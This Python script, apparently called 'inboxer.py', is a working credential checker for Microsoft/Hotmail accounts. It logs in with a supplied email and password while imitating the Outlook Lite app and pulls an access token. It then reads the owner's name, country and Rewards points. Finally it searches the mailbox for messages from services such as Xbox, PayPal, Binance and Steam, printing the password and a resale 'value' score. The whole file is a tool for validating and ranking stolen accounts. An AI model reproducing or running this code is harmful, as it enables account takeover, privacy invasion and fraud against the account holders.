#!/usr/bin/env python3
import sys
import requests
import urllib.parse
import user_agent
import json
import re
import uuid

def check_hotmail_inbox(email, password):
    """Check account - get detailed info"""
    try:
        # Step 1: OAuth login
        headers_auth = {
            "User-Agent": str(user_agent.generate_user_agent()),
            "X-Requested-With": "com.microsoft.outlooklite",
        }
        params = {
            "client_info": "1", "haschrome": "1", "login_hint": email, "mkt": "en",
            "response_type": "code", "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D"
        }
        url_auth = f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?{urllib.parse.urlencode(params)}"
        
        res_auth = requests.get(url_auth, headers=headers_auth, timeout=15)
        cok = res_auth.cookies.get_dict()
        
        # Parse urlPost and PPFT using regex
        urlpost_match = re.search(r'urlPost":"([^"]+)"', res_auth.text)
        ppft_match = re.search(r'value=\\"([^\\]+)\\"', res_auth.text)
        if not urlpost_match or not ppft_match:
            return {"status": "error", "message": "parse_error"}
        host = urlpost_match.group(1)
        ppft = ppft_match.group(1)
        
        ad_url = res_auth.url.split('haschrome=1')[0]
        
        payload = {
            "i13": "1", "login": email, "loginfmt": email, "type": "11",
            "LoginOptions": "1", "passwd": password, "PPFT": ppft, "PPSX": "PassportR",
            "i19": "9960"
        }
        headers_login = {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": str(user_agent.generate_user_agent()),
            "Referer": f"{ad_url}haschrome=1",
            "Cookie": f"MSPRequ={cok.get('MSPRequ')};uaid={cok.get('uaid')}; RefreshTokenSso={cok.get('RefreshTokenSso')}; MSPOK={cok.get('MSPOK')}; OParams={cok.get('OParams')};"
        }
        
        res_login = requests.post(host, data=payload, headers=headers_login, allow_redirects=False, timeout=15)
        login_cookies = res_login.cookies.get_dict()
        
        if not any(key in login_cookies for key in ["JSH", "JSHP", "ANON", "WLSSC"]):
            return {"status": "invalid"}
        
        # Step 2: Get access token
        cid = login_cookies.get('MSPCID', '').upper()
        location = res_login.headers.get('Location', '')
        
        if 'code=' not in location:
            return {
                "status": "valid",
                "email": email,
                "country": "XX",
                "services": ["Unable to get details"],
                "inbox_count": 0,
                "points": 0
            }
        
        auth_code = location.split('code=')[1].split('&')[0]
        auth_code = urllib.parse.unquote(auth_code)
        
        # Exchange code for token
        token_res = requests.post(
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/token",
            data={
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
                "code": auth_code,
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                "grant_type": "authorization_code",
            },
            timeout=15
        )
        
        if token_res.status_code != 200:
            return {
                "status": "valid",
                "email": email,
                "country": "XX",
                "services": ["Token error"],
                "inbox_count": 0,
                "points": 0
            }
        
        access_token = token_res.json().get('access_token', '')
        if not access_token:
            return {
                "status": "valid",
                "email": email,
                "country": "XX",
                "services": ["No token"],
                "inbox_count": 0,
                "points": 0
            }
        
        # Step 3: Get profile (name, country)
        name = ""
        country = "XX"
        
        try:
            profile_headers = {
                "User-Agent": "Outlook-Android/2.0",
                "Authorization": f"Bearer {access_token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Accept": "application/json",
            }
            profile_res = requests.get(
                "https://substrate.office.com/profileb2/v2.0/me/V1Profile",
                headers=profile_headers,
                timeout=10
            )
            if profile_res.status_code == 200:
                profile_data = profile_res.json()
                if 'names' in profile_data and len(profile_data['names']) > 0:
                    name = profile_data['names'][0].get('displayName', '')
                if 'accounts' in profile_data and len(profile_data['accounts']) > 0:
                    loc = profile_data['accounts'][0].get('location', '')
                    if loc:
                        country = loc[:2].upper()
        except:
            pass
        
        # Step 4: Get Microsoft Rewards points
        rewards_points = 0
        rewards_level = ""
        try:
            # Build cookie string from login cookies
            cookie_str = "; ".join([f"{k}={v}" for k, v in login_cookies.items()])
            rewards_headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Cookie": cookie_str,
                "Accept": "application/json",
            }
            # Try to get rewards dashboard
            rewards_res = requests.get(
                "https://rewards.bing.com/api/getuserinfo?type=dashboard",
                headers=rewards_headers,
                timeout=10,
                allow_redirects=True
            )
            if rewards_res.status_code == 200:
                try:
                    rewards_data = rewards_res.json()
                    if 'dashboard' in rewards_data:
                        user_status = rewards_data['dashboard'].get('userStatus', {})
                        rewards_points = user_status.get('availablePoints', 0)
                        rewards_level = user_status.get('levelInfo', {}).get('activeLevel', '')
                    elif 'userStatus' in rewards_data:
                        rewards_points = rewards_data['userStatus'].get('availablePoints', 0)
                        rewards_level = rewards_data['userStatus'].get('levelInfo', {}).get('activeLevel', '')
                except:
                    pass
        except:
            pass
        
        # Step 5: Get inbox count and service checks
        search_headers = {
            "User-Agent": "Outlook-Android/2.0",
            "Authorization": f"Bearer {access_token}",
            "X-AnchorMailbox": f"CID:{cid}",
            "Accept": "application/json",
            "Content-Type": "application/json"
        }
        
        def search_emails(query):
            """Search emails and return count"""
            try:
                payload = {
                    "Cvid": str(uuid.uuid4()),
                    "Scenario": {"Name": "owa.react"},
                    "TimeZone": "UTC",
                    "TextDecorations": "Off",
                    "EntityRequests": [{
                        "EntityType": "Conversation",
                        "ContentSources": ["Exchange"],
                        "Filter": {"Or": [{"Term": {"DistinguishedFolderName": "msgfolderroot"}}]},
                        "From": 0,
                        "Query": {"QueryString": query},
                        "Size": 1,
                        "Sort": [{"Field": "Time", "SortDirection": "Desc"}],
                        "EnableTopResults": False
                    }],
                    "LogicalId": str(uuid.uuid4())
                }
                res = requests.post("https://outlook.live.com/search/api/v2/query",
                    json=payload, headers=search_headers, timeout=10)
                if res.status_code == 200:
                    data = res.json()
                    if 'EntitySets' in data:
                        for es in data['EntitySets']:
                            # Try multiple fields for count
                            if 'ResultSets' in es and len(es['ResultSets']) > 0:
                                return es['ResultSets'][0].get('Total', es.get('TotalEstimatedCount', 0))
                            return es.get('TotalEstimatedCount', 0)
            except:
                pass
            return 0
        
        # Get counts for various services
        inbox_count = search_emails("*")
        
        # Microsoft services
        xbox_count = search_emails("from:xbox.com OR from:xbox@xbox.com")
        gamepass_count = search_emails("gamepass OR game pass")
        microsoft_count = search_emails("from:microsoft.com")
        ms_purchases = search_emails("from:microsoft.com (order OR purchase OR receipt)")
        ms_subscriptions = search_emails("from:microsoft.com (subscription OR renew)")
        ms_giftcard = search_emails("gift card OR redeem code OR prepaid")
        bing_rewards = search_emails("from:microsoft.com (bing rewards OR microsoft rewards OR reward points)")
        rewards_redeem = search_emails("from:microsoft.com (redeem OR redeemed OR gift card earned)")
        
        # Gaming
        psn_count = search_emails("from:playstation.com OR from:sony.com playstation")
        steam_count = search_emails("from:steampowered.com OR from:steam")
        epic_count = search_emails("from:epicgames.com")
        
        # Streaming
        netflix_count = search_emails("from:netflix.com")
        spotify_count = search_emails("from:spotify.com")
        disney_count = search_emails("from:disneyplus.com OR from:disney.com")
        
        # Social
        facebook_count = search_emails("from:facebook.com OR from:facebookmail.com")
        twitter_count = search_emails("from:twitter.com OR from:x.com")
        instagram_count = search_emails("from:instagram.com")
        linkedin_count = search_emails("from:linkedin.com")
        tiktok_count = search_emails("from:tiktok.com")
        discord_count = search_emails("from:discord.com")
        
        # Shopping/Payment
        amazon_count = search_emails("from:amazon")
        paypal_count = search_emails("from:paypal.com")
        ebay_count = search_emails("from:ebay.com")
        
        # Tech/Cloud
        apple_count = search_emails("from:apple.com OR from:icloud.com")
        google_count = search_emails("from:google.com OR from:gmail.com")
        yahoo_count = search_emails("from:yahoo.com")
        
        # Crypto
        pinetwork_count = search_emails("from:minepi.com OR pinetwork OR pi network")
        binance_count = search_emails("from:binance.com OR binance")
        sweatwallet_count = search_emails("from:sweateconomy.com OR sweatwallet OR sweat wallet")
        
        # Hosting/Domains
        vps_count = search_emails("vps OR from:vultr.com OR from:digitalocean.com OR from:linode.com OR from:ovh.com")
        namecheap_count = search_emails("from:namecheap.com")
        
        # Determine Xbox/GamePass status
        xbox_sub = "YES" if (xbox_count > 0 or gamepass_count > 0) else "NO"
        
        # Build detailed output
        details = []
        details.append(f"ACCOUNT: {email}:{password}")
        details.append(f"Country: {country} | Name: {name}")
        details.append(f"Inbox Count: {inbox_count}")
        if rewards_points > 0:
            level_str = f" ({rewards_level})" if rewards_level else ""
            details.append(f"🎁 Bing Rewards: {rewards_points:,} points{level_str}")
        details.append("----------------------------------------")
        details.append("[MICROSOFT STATUS]")
        details.append(f"  • Xbox/GamePass: [ {xbox_sub} ] ({xbox_count + gamepass_count} emails)")
        details.append(f"  • Microsoft Total: {microsoft_count} emails")
        if ms_purchases > 0:
            details.append(f"  • Purchases/Orders: {ms_purchases} emails")
        if ms_subscriptions > 0:
            details.append(f"  • Subscriptions: {ms_subscriptions} emails")
        if ms_giftcard > 0:
            details.append(f"  • Gift Cards/Codes: {ms_giftcard} emails")
        if bing_rewards > 0:
            details.append(f"  • Bing/MS Rewards: {bing_rewards} emails")
        if rewards_redeem > 0:
            details.append(f"  • Rewards Redeemed: {rewards_redeem} emails")
        
        details.append("[GAMING]")
        gaming_found = False
        if psn_count > 0:
            details.append(f"  • PlayStation: {psn_count} emails")
            gaming_found = True
        if steam_count > 0:
            details.append(f"  • Steam: {steam_count} emails")
            gaming_found = True
        if epic_count > 0:
            details.append(f"  • Epic Games: {epic_count} emails")
            gaming_found = True
        if not gaming_found:
            details.append("  • None found")
        
        details.append("[STREAMING]")
        streaming_found = False
        if netflix_count > 0:
            details.append(f"  • Netflix: {netflix_count} emails")
            streaming_found = True
        if spotify_count > 0:
            details.append(f"  • Spotify: {spotify_count} emails")
            streaming_found = True
        if disney_count > 0:
            details.append(f"  • Disney+: {disney_count} emails")
            streaming_found = True
        if not streaming_found:
            details.append("  • None found")
        
        details.append("[SOCIAL]")
        social_found = False
        if facebook_count > 0:
            details.append(f"  • Facebook: {facebook_count} emails")
            social_found = True
        if twitter_count > 0:
            details.append(f"  • Twitter/X: {twitter_count} emails")
            social_found = True
        if instagram_count > 0:
            details.append(f"  • Instagram: {instagram_count} emails")
            social_found = True
        if linkedin_count > 0:
            details.append(f"  • LinkedIn: {linkedin_count} emails")
            social_found = True
        if tiktok_count > 0:
            details.append(f"  • TikTok: {tiktok_count} emails")
            social_found = True
        if discord_count > 0:
            details.append(f"  • Discord: {discord_count} emails")
            social_found = True
        if not social_found:
            details.append("  • None found")
        
        details.append("[SHOPPING/PAYMENT]")
        shopping_found = False
        if amazon_count > 0:
            details.append(f"  • Amazon: {amazon_count} emails")
            shopping_found = True
        if paypal_count > 0:
            details.append(f"  • PayPal: {paypal_count} emails")
            shopping_found = True
        if ebay_count > 0:
            details.append(f"  • eBay: {ebay_count} emails")
            shopping_found = True
        if not shopping_found:
            details.append("  • None found")
        
        details.append("[TECH/CLOUD]")
        tech_found = False
        if apple_count > 0:
            details.append(f"  • Apple: {apple_count} emails")
            tech_found = True
        if google_count > 0:
            details.append(f"  • Google: {google_count} emails")
            tech_found = True
        if yahoo_count > 0:
            details.append(f"  • Yahoo: {yahoo_count} emails")
            tech_found = True
        if not tech_found:
            details.append("  • None found")
        
        details.append("[CRYPTO]")
        crypto_found = False
        if pinetwork_count > 0:
            details.append(f"  • Pi Network: {pinetwork_count} emails")
            crypto_found = True
        if binance_count > 0:
            details.append(f"  • Binance: {binance_count} emails")
            crypto_found = True
        if sweatwallet_count > 0:
            details.append(f"  • Sweat Wallet: {sweatwallet_count} emails")
            crypto_found = True
        if not crypto_found:
            details.append("  • None found")
        
        details.append("[HOSTING/DOMAINS]")
        hosting_found = False
        if vps_count > 0:
            details.append(f"  • VPS Services: {vps_count} emails")
            hosting_found = True
        if namecheap_count > 0:
            details.append(f"  • Namecheap: {namecheap_count} emails")
            hosting_found = True
        if not hosting_found:
            details.append("  • None found")
        
        service_text = "\n".join(details)
        
        # Calculate points score (for sorting)
        points = inbox_count + (xbox_count * 10) + (gamepass_count * 10) + (psn_count * 5) + (steam_count * 3) + (netflix_count * 3) + (spotify_count * 3) + (paypal_count * 5) + (amazon_count * 3) + (binance_count * 10) + (pinetwork_count * 5) + (apple_count * 3) + (google_count * 2) + rewards_points
        
        return {
            "status": "valid",
            "email": email,
            "country": country,
            "services": [service_text],
            "inbox_count": inbox_count,
            "name": name,
            "xbox": xbox_sub,
            "psn_count": psn_count,
            "rewards_points": rewards_points,
            "points": points
        }
        
    except requests.exceptions.Timeout:
        return {"status": "error", "message": "timeout"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(json.dumps({"status": "error", "message": "Usage: inboxer.py email password"}))
        sys.exit(1)
    
    result = check_hotmail_inbox(sys.argv[1], sys.argv[2])
    print(json.dumps(result))
